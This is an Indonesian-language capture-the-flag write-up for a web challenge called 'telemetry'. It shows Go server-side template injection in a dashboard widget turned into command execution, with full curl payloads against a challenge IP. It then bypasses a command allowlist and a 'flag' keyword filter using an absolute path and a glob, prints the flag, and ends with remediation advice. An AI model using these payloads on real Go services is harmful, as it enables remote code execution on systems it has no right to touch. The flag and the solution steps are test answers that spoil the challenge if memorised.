# telemetry

| Field | Keterangan |
| :--- | :--- |
| **Event** | THE ACE CTF 2026 |
| **Kategori** | Web Exploitation |
| **Vulnerability** | Go SSTI -> RCE, Command Allowlist Bypass (CWE-1336, CWE-78) |
| **Tools** | curl, shell |

## Ringkasan
Web berisi kumpulan dokumentasi API dengan dashboard yang memiliki widget `widget_alert`. Backend Go merender nilai widget tersebut sebagai template, sehingga memasukkan `{{.Session.RunDiagnosticCheck "id"}}` menghasilkan eksekusi perintah. Setelah RCE, flag tetap tidak bisa dibaca karena ada filter command dan regex `flag`, tapi bisa dilewati dengan absolute path `/bin/cat /f*.txt`.

## Reconnaissance & Analisis
Challenge hanya memberi URL. Buka web:

![Halaman dokumentasi API](./assets/01.png)

Web berisi kumpulan dokumentasi API. Bagian menarik ada di dashboard karena ada `widget_alert`:

![Dashboard dengan widget_alert](./assets/02.png)

![Tampilan dashboard](./assets/03.png)

Coba beberapa payload SSTI. Dari deskripsi dan nama web ("siti" -> SSTI), value `widget_alert` dicoba diganti payload:

```bash
curl -X POST -H "X-API-Key: dev-key-12345" -H "Content-Type: application/json" \
  -d '{"widget_alert":"${7*7}"}' http://34.47.176.25:8091/dashboard
```

Hasilnya hanya teks biasa, tidak dirender. Ganti ke `{{7*7}}`, justru seluruh web gagal dirender, hipotesis kuat backend menggunakan Go:

![Payload gagal render](./assets/04.png)

Akses endpoint lain, `/api/v1/diagnostics`, yang mengembalikan daftar objek. Objek paling bawah tampak seperti tempat memasukkan shell:

![Endpoint diagnostics](./assets/05.png)

## Akar Kerentanan

1. **SSTI di nilai widget**: value `widget_alert` disisipkan langsung ke template Go tanpa escaping, sehingga sintaks `{{...}}` dieksekusi server-side.
2. **Method sensitif diekspos lewat template**: `{{.Session.RunDiagnosticCheck "..."}}` menjalankan shell command, mengubah SSTI menjadi RCE penuh.
3. **Filter berbasis regex/allowlist yang longgar**: pembatasan command dan kata `flag` bisa dilewati dengan absolute path dan glob `f*.txt`.

## Eksploitasi

Kirim method Go dengan string command:

```bash
curl -X POST -H "X-API-Key: dev-key-12345" -H "Content-Type: application/json" \
  -d '{"widget_alert":"{{.Session.RunDiagnosticCheck \"id\"}}"}' http://34.47.176.25:8091/dashboard
```

Respons:

```html
<div class="body">uid=100(app) gid=101(app) groups=101(app),101(app)</div>
```

RCE berhasil. Ganti `id` menjadi `ls /` untuk melihat daftar direktori, dan terlihat `flag.txt`:

![Output ls](./assets/06.png)

`cat flag.txt` ditolak: ada 2 larangan, yaitu command yang tidak diizinkan dan akses kata `flag`. Enumerasi menemukan command yang diizinkan:

```text
whoami, uptime, uname, hostname, date, df, du, free, netstat, ps, who, w, top,
vmstat, iostat, ping, dmesg, lsof, ss, ip, ifconfig, arp, route, dig, nslookup,
curl, wget, stat, file, wc, diff, cmp, readlink, basename, dirname, find, id, ls
```

Solusinya: pakai absolute path `/bin/cat` (untuk lolos allowlist command) dan glob `/f*.txt` (untuk lolos regex `flag`):

```bash
curl -s -X POST -H "X-API-Key: dev-key-12345" -H "Content-Type: application/json" \
  -d '{"widget_alert":"{{.Session.RunDiagnosticCheck \"/bin/cat /f*.txt\"}}"}' \
  http://34.47.176.25:8091/dashboard
```

![Eksekusi cat via glob](./assets/07.png)

![Flag ditemukan](./assets/08.png)

Referensi:
- https://linuxize.com/post/linux-cat-command/
- https://chatgpt.com/share/6a4ecce3-b948-83ec-8e29-56d52e1fca74

## Remediasi

- **Jangan render input pengguna sebagai template Go**: pisahkan data dari kode template; gunakan `text/template` dengan data terstruktur, bukan menyisipkan string mentah.
- **Jangan ekspos method objek sensitif ke template**: batasi fungsi yang tersedia di dalam template dan jangan pernah menyediakan method eksekusi command.
- **Perkuat allowlist command**: verifikasi berbasis binary path lengkap yang di-hash, bukan nama command; blokir glob, absolute path tak dikenal, dan parameter bebas.
- **Batasi hak proses**: jalankan service dengan user minim hak dan filesystem read-only kecuali direktori yang dibutuhkan.

## Flag

```text
ACE{158f2ec091fdc23c16044868e894082d40dcbc61}
```
